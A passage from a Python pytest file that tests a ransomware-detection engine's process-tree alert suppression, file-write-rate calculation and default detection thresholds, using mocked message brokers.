        child = tree.add_process(pid=2000, ppid=1000, name="child.exe", auto_fill_parents=False)
        child.threat_level = "High"

        # Child alert should NOT be skipped
        should_skip = detection_engine._should_skip_alert_due_to_parent(child)
        assert should_skip is False


class TestHelperMethods:
    """Test helper methods"""

    @pytest.fixture
    def mock_broker(self):
        broker = Mock(spec=MessageBroker)
        broker.subscribe = AsyncMock()
        broker.publish = AsyncMock()
        return broker

    @pytest.fixture
    def detection_engine(self, mock_broker):
        return DetectionEngine(mock_broker)

    def test_calculate_file_write_rate(self, detection_engine):
        """Test file write rate calculation"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="test.exe", auto_fill_parents=False)

        # Add timestamps spanning 10 seconds with 50 files
        now = datetime.now()
        for i in range(50):
            node.file_write_timestamps.append(now - timedelta(seconds=i*0.2))

        rate = detection_engine._calculate_file_write_rate(node)

        assert rate > 0
        assert rate > 4.0  # Should be around 5 files/sec

    def test_calculate_file_write_rate_empty(self, detection_engine):
        """Test file write rate with no timestamps"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="test.exe", auto_fill_parents=False)

        rate = detection_engine._calculate_file_write_rate(node)
        assert rate == 0.0


def test_detection_thresholds():
    """Test detection threshold configuration"""
    broker = MessageBroker(host="localhost", port=6379)
    engine = DetectionEngine(broker)

    # Check default thresholds - using attribute access for dataclass
    assert hasattr(engine.thresholds, 'rapid_encryption_files_per_second')
    assert hasattr(engine.thresholds, 'high_entropy_threshold')
    assert hasattr(engine.thresholds, 'mass_deletion_threshold')
    assert hasattr(engine.thresholds, 'suspicion_score_alert_threshold')


if __name__ == "__main__":
    pytest.main([__file__, "-v", "--tb=short"])
